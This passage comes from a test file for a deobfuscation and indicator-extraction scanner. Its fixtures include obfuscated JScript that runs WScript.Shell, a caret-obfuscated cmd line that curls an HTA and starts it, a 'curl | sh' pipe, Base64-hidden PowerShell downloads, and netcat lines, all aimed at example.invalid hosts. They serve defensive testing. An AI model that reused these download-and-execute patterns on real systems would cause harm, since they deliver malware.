    "WScript.Echo('' + t);",
    "var u = ''; a: for (var i = 0; i < 3; i++) { try { for (var j = 0; j < 2; j++) { if (j == 1) continue a; u += j; } } finally { u += 'f'; if (i == 1) break a; } }",
    "WScript.Echo('' + u);",
    "var w = '', n = 0; a: do { n++; for (;;) { if (n < 3) continue a; break a; } } while (w += 'c', n < 5);",
    "WScript.Echo('' + w + n);",
  ].join('\n');
  assert.deepEqual(echoes(src), ['001020', '011', '0f0f', 'cc3']);
});

test('labels: a break, continue or return that would leave the code eval or Function runs throws, before any of it runs', () => {
  const src = [
    // (The label is the caller's, not the code's: a SyntaxError.)
    "var s = ''; try { outer: for (var i = 0; i < 3; i++) { for (var j = 0; j < 3; j++) { if (j == 1) eval('continue outer'); s += j; } } } catch (e) { s += 'E'; }",
    "WScript.Echo('' + s);",
    "var t = ''; try { for (var i = 0; i < 3; i++) { t += i; eval('t += \"x\"; break'); } } catch (e) { t += 'c'; }",
    "WScript.Echo('' + t);",
    "var u = ''; try { eval('return 1'); } catch (e) { u = 'threw'; }",
    "WScript.Echo('' + u);",
    "var v = ''; try { var f = new Function('s', 'return s + 1; break;'); v = 'made'; } catch (e) { v = 'threw'; }",
    "WScript.Echo('' + v);",
    "var w = ''; try { eval('var h = function () { break; }; w = \"made\";'); } catch (e) { w = 'threw'; }",
    "WScript.Echo('' + w);",
    // (Its own loops, switches, labels and functions are its own.)
    "var x = ''; for (var i = 0; i < 2; i++) { eval('for (;;) { x += \"y\"; break; } a: { x += \"z\"; break a; } switch (1) { case 1: x += \"s\"; break; }'); }",
    "WScript.Echo('' + x);",
    "var g = new Function('a', 'for (var k = 0; k < 2; k++) { if (k) continue; a += k; } return a;');",
    "WScript.Echo('' + g('q'));",
  ].join('\n');
  assert.deepEqual(echoes(src), ['0E', '0c', 'threw', 'threw', 'threw', 'yzsyzs', 'q0']);
});

test('labels: code given to eval or Function the parser does not read whole is not known to have run; a default and a label it reads are read', () => {
  const run = (body, how) => {
    const call = how === 'eval' ? 'eval(' + JSON.stringify(body) + ')' : 'Function(' + JSON.stringify(body) + ')()';
    return "var r = 'ok'; outer: for (var i = 0; i < 1; i++) { try { " + call + "; r += '-ran'; } catch (e) { r = 'threw'; } }\nWScript.Echo('' + r);";
  };
  const cases = [
    // A parameter's default: read, a SyntaxError in it found.
    ['function f(a = function(){ break; }) {} 0', 'threw'],
    ['function f(a = () => { continue; }) {} 0', 'threw'],
    ['function f(a = function(){ for (;;) break; }) {} 0', 'ok-ran'],
    // A label inside a statement of the same label.
    ['L: { L: ; }', 'threw'],
    ['L: L: for (;;) break;', 'threw'],
    ['L: { } L: { }', 'ok-ran'],
    // A statement the parser dropped that may hold one: not known.
    ['var [a = function(){ break }] = [];', null],
    ['var {a = function(){ break }} = {};', null],
    ['class C { m() { break } }', null],
    ['class C { m() { for (;;) continue; } }', null],
    ['class C { static { return; } }', null],
    ['class C { m() { return 1; } ', null],
    ['var {a = `${ function(){ return 1 } }`} = {};', null],
    ['class C { m() { `${ return 1 }` } }', null],
    ['o.class; [a = 1] = [], { if (x) { return } }', null],
    ['o.function(a) { return }', null],
    ['class C { m() { return } } { if (x) { return } }', null],
    // A `return` in a class's method, or in a function, is its own.
    ['class C { m() { return 1; } }', 'ok-ran'],
    ['class C { constructor(a) { if (a) { return; } } get x() { return 1; } set x(v) { return; } static s() { return 2; } }', 'ok-ran'],
    ['class C { *g() { return 1; } async m() { return 1; } [`k`]() { return 1; } }', 'ok-ran'],
    ['class C { f = () => { return 1; }; h = function () { return 2; }; static { (function () { return 3; })(); } }', 'ok-ran'],
    ['var [a = function(){ return 1 }] = []; var {b = () => { return 2 }} = {};', 'ok-ran'],
    ["class C { m() { return '}'; } } /* return */ var s = 'return';", 'ok-ran'],
  ];
  for (const [body, want] of cases) for (const how of ['eval', 'Function']) {
    assert.deepEqual(echoes(run(body, how)), [want], how + ' ' + body);
  }
});

test('labels: code eval runs that holds a class with a `return` in a method is followed: its URL and rating stay', async () => {
  const code = "class K { m() { return 1; } }\nvar x = [\"ht\",\"tp://dl.exa\",\"mple.invalid/c6\"].join(\"\");\nnew ActiveXObject(\"WScript.Shell\").Run(\"cmd /c echo \" + x, 0);";
  const src = 'eval(' + JSON.stringify(code.split('').reverse().join('')) + '.split("").reverse().join(""));';
  const all = flat(await scan(src, 'js'));
  const top = all.find(f => f.d === 0 && f.encoding === 'JScript deobfuscation');
  assert.ok(top && top.severity === 'critical' && top.iocs.some(i => i.url === 'http://dl.example.invalid/c6'), JSON.stringify(top && [top.severity, top.iocs]));
  const layer = all.find(f => f.encoding === 'JScript eval');
  assert.ok(layer && layer.severity === 'critical' && layer.iocs.some(i => i.url === 'http://dl.example.invalid/c6'));
});

// ── From real files: cmd.exe `for %p`, a host after curl, a version, ─────
// ── a short Base64 string in a string table ───────────────────────────────

test('cmd.exe: a `for %p` command line in notes (not a batch file) keeps its variable', () => {
  const text = [
    'NOTES ABOUT A SAMPLE:',
    '%COMSPEC% /c s^t^a^r^t "" /min %COMSPEC% /c "(for %p in (%LocalAppData%\\x.hta) do c^u^r^l -sLko "%p" dl.example.com/doss & s^t^a^r^t "" "%p")"',
    'MORE NOTES',
  ].join('\n');
  const t = cands('_findCmdEvalCandidates', text, 'plaintext')[0].deobfuscated;
  assert.match(t, /^curl -sLko "%LocalAppData%\\x\.hta" dl\.example\.com\/doss$/m);
  assert.doesNotMatch(t, /for LocalAppData/);
  // (A batch file reads `%p in (%` as a variable: as cmd.exe does.)
  const bat = cands('_findCmdEvalCandidates', text, 'bat')[0].deobfuscated;
  assert.doesNotMatch(bat, /^curl -sLko "%LocalAppData%/m);
});

test('cmd.exe: a text is read one way: a `%%p` loop makes it a batch file; a `for %p` in a comment or after another word reads nothing', () => {
  const tl = (text) => (cands('_findCmdEvalCandidates', text, 'plaintext')[0] || {}).deobfuscated || '';
  const loops = [
    'set a=dl.exa',
    'set b=mple.invalid',
    'for %%p in (%a%) do for %%q in (%b%) do cmd /c echo http://%%p%%q/f6',
  ];
  for (const extra of ['rem for %i in (x) do echo %i', ':: for %i in (x) do echo %i', 'for %i in (x) do echo %i', 'echo y & rem for %i in (x) do echo %i']) {
    const t = tl(loops.concat(extra).join('\n'));
    assert.match(t, /http:\/\/dl\.example\.invalid\/f6/, extra);
    assert.doesNotMatch(t, /%dl\.exa%/, extra);
  }
  const d = new L.EncodedContentDetector();
  // (Only where a command starts.)
  assert.equal(d._cmdForLine('note: for %p in (a) do x'), false);
  assert.equal(d._cmdForLine('echo for %p in (a) do x'), false);
  assert.equal(d._cmdForLine('rem (for %p in (a) do x)'), false);
  assert.equal(d._cmdForLine('@for %p in (a) do x'), true);
  assert.equal(d._cmdForLine('x & for %p in (a) do x'), true);
  assert.equal(d._cmdForLine('cmd /c "for %p in (a) do x"'), true);
  assert.equal(d._cmdForLine('if 1==1 (for %p in (a) do x)'), true);
  assert.equal(d._cmdForLine('for %p in (a) do x\nfor %%q in (b) do y'), false);
  // Hostile: a megabyte of `for`s, of words before one, of lines.
  for (const t of ['for '.repeat(250000), 'a '.repeat(500000) + 'for %p in (', ('x for %p in (\n').repeat(80000), ('rem for %p in (a)\n').repeat(60000)]) {
    const t0 = Date.now();
    d._cmdForLine(t);
    assert.ok(Date.now() - t0 < 2000, 'took ' + (Date.now() - t0) + ' ms');
  }
});

test('indicators: a host curl or wget fetches without a scheme is one; options, their values and file names are not', () => {
  const d = new L.EncodedContentDetector();
  const dec = (t) => Array.from(d._extractIOCsFromDecoded(new TextEncoder().encode(t)), i => i.type + ' ' + i.url).sort();
  const sweep = (t) => Array.from(L.extractInterestingStringsCore(t, { existingValues: [] }).findings, i => i.type + ' ' + i.url).sort();
  const cases = [
    ['curl -sLko "%LocalAppData%\\x.hta" dl.example.com/doss & start x', ['URL dl.example.com/doss']],
    ['cmd /c c:\\windows\\system32\\curl.exe -o out.txt a.example.com', ['Domain a.example.com']],
    ['curl -H "Host: h.example.com" -A x.y.z b.example.com:8080/p?q=1', ['URL b.example.com:8080/p?q=1']],
    ['x=$(wget -O- c.example.org/x.sh) ; sudo wget --header=a.example.net d.example.net', ['Domain d.example.net', 'URL c.example.org/x.sh']],
    ['curl --output f.bin --data e.example.com --url g.example.com/u', ['URL g.example.com/u']],
    ['echo curl is great example.com', []],
    ['curl file.txt x.hta setup.exe', []],
    ['curl %HOST%/p $h/p https://u.example.com/full', ['URL https://u.example.com/full']],
  ];
  for (const [t, want] of cases) {
    const got = dec(t).filter(x => !/^File Path/.test(x));
    assert.deepEqual(got, want.slice().sort(), 'decoded: ' + t);
    assert.deepEqual(sweep(t).filter(x => !/^File Path|^IP/.test(x)), want.slice().sort(), 'sweep: ' + t);
  }
});

test('indicators: a version after a product name (User-Agent) is not an address; an address still is', () => {
  const d = new L.EncodedContentDetector();
  const ips = (t) => Array.from(d._extractIOCsFromDecoded(new TextEncoder().encode(t)).filter(i => i.type === 'IP Address'), i => i.url);
  const sweep = (t) => Array.from(L.extractInterestingStringsCore(t, { existingValues: [] }).findings.filter(i => i.type === 'IP Address'), i => i.url);
  for (const t of ['Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/4.0.249.0 Safari/537.36', "'User-Agent' = 'Chrome/102.0.0.0'", 'YaBrowser/22.7.1.2']) {
    assert.deepEqual(ips(t), [], t);
    assert.deepEqual(sweep(t), [], t);
  }
  for (const t of ['connect 45.67.89.10 now', 'nc -v 45.67.89.10 80', 'host=45.67.89.10;', 'files/45.67.89.10']) {
    assert.deepEqual(ips(t), ['45.67.89.10'], t);
    assert.deepEqual(sweep(t), ['45.67.89.10'], t);
  }
});

test('indicators: the curl / wget reader takes a host only where it knows every word before it', () => {
  const U = L.UrlNormalizeUtil;
  const got = (t) => Array.from(U.fetchedWithoutScheme(t), h => h.value);
  const cases = [
    // Options it does not know end the reading of the command.
    ['curl --made-up-option internal.example.invalid dl.example.invalid/a', []],
    ['curl -j -% x.example.invalid dl.example.invalid/a', []],
    ['wget --no-such-thing=1 dl.example.invalid/x', []],
    // Options curl and wget have, with their values.
    ['curl --noproxy internal.example.invalid --proxy1.0 p.example.invalid:3128 --tlsuser u.local --hostpubsha256 abc.def dl.example.invalid/a', ['dl.example.invalid/a']],
    ['curl --engine e.local --crlfile c.local --ftp-account a.local --proxy-cacert ca.local -: dl.example.invalid/a --next o.example.invalid/b', ['dl.example.invalid/a', 'o.example.invalid/b']],
    ['wget -nv -e robots=off -np -r --progress dot --default-page index.php5 --max-redirect 3 dl.example.invalid/x', ['dl.example.invalid/x']],
    ['curl --no-progress-meter -sSL get.example.invalid | sh', ['get.example.invalid']],
    // A word it does not know: prose, a variable, a command's output.
    ['Curl up with ASP.NET and read it.', []],
    ['curl up with asp.example.invalid', []],
    ['curl `cat h.local` dl.example.invalid/a', []],
    ['curl --form-escape name=val.local dl.example.invalid/a', []],
    // The command: a path, quoted or not, after sudo and its options.
    ['"C:\\Program Files\\curl\\curl.exe" dl.example.invalid/a', ['dl.example.invalid/a']],
    ["'/usr/bin/wget' dl.example.invalid/b", ['dl.example.invalid/b']],
    ['sudo -u root -E wget dl.example.invalid/c', ['dl.example.invalid/c']],
    ['doas -u root curl dl.example.invalid/d', ['dl.example.invalid/d']],
    ['sudo -u root echo curl dl.example.invalid/e', []],
    ['"curl" dl.example.invalid/f', []],
    ['say "curl" dl.example.invalid/g', []],
  ];
  for (const [t, want] of cases) assert.deepEqual(got(t), want, t);
  // Every option of the curl and wget on the box is known to the reader
  // (`curl --help all`, `wget --help`), when they are there to ask.
  let help = '';
  try { help = require('child_process').execFileSync('curl', ['--help', 'all'], { encoding: 'utf8', timeout: 5000 }); } catch (_) { /* not on this box */ }
  for (const m of help.matchAll(/^\s*(?:-(\S), )?--([\w.-]+)( <[^>]+>)?/gm)) {
    if (m[2] === 'help' || m[2] === 'url' || m[1] === 'h') continue;
    const t = 'curl --' + m[2] + (m[3] ? ' v.local' : '') + ' dl.example.invalid/h';
    assert.deepEqual(got(t), ['dl.example.invalid/h'], t);
    if (m[1]) assert.deepEqual(got('curl -' + m[1] + (m[3] ? ' v.local' : '') + ' dl.example.invalid/h'), ['dl.example.invalid/h'], '-' + m[1]);
  }
});

test('indicators: a dotted quad is a version only after a product\'s name; after any other word it is an address', () => {
  const d = new L.EncodedContentDetector();
  const ips = (t) => Array.from(d._extractIOCsFromDecoded(new TextEncoder().encode(t)).filter(i => i.type === 'IP Address'), i => i.url).sort();
  const sweep = (t) => Array.from(L.extractInterestingStringsCore(t, { existingValues: [] }).findings.filter(i => i.type === 'IP Address'), i => i.url).sort();
  const addresses = [
    ['1286536309.586 921 192.0.2.68 TCP_MISS/200 507 POST http://rcv.example.invalid/x - DIRECT/198.51.100.23 text/html', ['198.51.100.23']],
    ['GET http://cdn.example.invalid/y - HIER_DIRECT/203.0.113.77 application/octet-stream', ['203.0.113.77']],
    ['CONNECT upd.example.invalid:443 - FIRSTUP_PARENT/192.0.2.15 -', ['192.0.2.15']],
    ['Connected to Gateway/198.51.100.40 ok', ['198.51.100.40']],
    ['"peer": "Remote/203.0.113.9",', ['203.0.113.9']],
    ['C2 list: Primary/198.51.100.81 Backup/203.0.113.82', ['198.51.100.81', '203.0.113.82']],
    ['Chromium-like/198.51.100.7 and Chrome_x/198.51.100.8', ['198.51.100.7', '198.51.100.8']],
  ];
  for (const [t, want] of addresses) {
    assert.deepEqual(ips(t).filter(x => !/^192\.0\.2\.68$/.test(x)), want, t);
    assert.deepEqual(sweep(t).filter(x => want.includes(x)), want, t);
  }
  for (const t of ['Mozilla/4.0 (compatible) Firefox/1.5.0.11', '<meta:generator>LibreOffice/6.0.7.3$Linux_X86_64</meta:generator>', 'Edg/102.0.1245.33 OPR/89.0.4447.51 YaBrowser/22.7.1.2 HeadlessChrome/102.0.5005.61']) {
    assert.deepEqual(ips(t), [], t);
    assert.deepEqual(sweep(t), [], t);
  }
  assert.equal(L.UrlNormalizeUtil.isProductVersionBefore('x' + 'A'.repeat(100000) + '/'), false);
});

test('a short Base64 string a script resolved (a string table) is read for what it decodes to', async () => {
  const b = Buffer.from('https://dl.example.invalid/p').toString('base64');
  const src = [
    "var _t = ['" + b.split('').reverse().join('') + "'.split('').reverse().join(''), 'WScript.Shell'];",
    'function g(i) { return _t[i]; }',
    'var x = new ActiveXObject(g(1));',
    "x.Run('powershell -c iwr ' + Buffer.from(g(0), 'base64').toString());",
  ].join('\n');
  const all = flat(await scan(src, 'js'));
  const js = all.find(f => f.encoding === 'JScript deobfuscation');
  assert.ok(js, 'a JScript finding');
  assert.ok(js.iocs.some(i => i.url === 'https://dl.example.invalid/p'), JSON.stringify(js.iocs));
  // (Base64 of bytes that are not text, and Base64 that was in the
  // source as written, say nothing new.)
  const quiet = "var _t = ['" + Buffer.from([1, 2, 3, 250, 251, 252, 0, 7, 8, 9, 10, 11]).toString('base64').split('').reverse().join('') + "'.split('').reverse().join('')];\nWScript.Echo(_t[0]);";
  assert.equal(flat(await scan(quiet, 'js')).filter(f => f.encoding === 'JScript deobfuscation').length, 0);
});

test('hostile: the curl reader and the Base64 reading of resolved strings stay linear and bounded', async () => {
  const U = L.UrlNormalizeUtil;
  for (const t of ['curl '.repeat(200000), 'curl ' + '-a '.repeat(300000), 'curl ' + 'a.'.repeat(500000) + 'com', 'curl "' + 'x'.repeat(1000000), ('curl -o ' + 'b.example.com/' + 'p'.repeat(3000) + ' ').repeat(300)]) {
    const t0 = Date.now();
    const r = U.fetchedWithoutScheme(t);
    assert.ok(Date.now() - t0 < 2000, 'took ' + (Date.now() - t0) + ' ms');
    assert.ok(r.length <= 64);
  }
  // Thousands of resolved Base64 strings: the novelty work bounds them.
  const many = 'var a = [];\nfor (var i = 0; i < 20000; i++) a.push(String.fromCharCode(97 + i % 26) + \'' + Buffer.from('http://x' + '.example.invalid/q').toString('base64') + '\'.slice(1));\nWScript.Echo(a.join(","));';
  const t0 = Date.now();
  await scan(many, 'js');
  assert.ok(Date.now() - t0 < 20000);
});
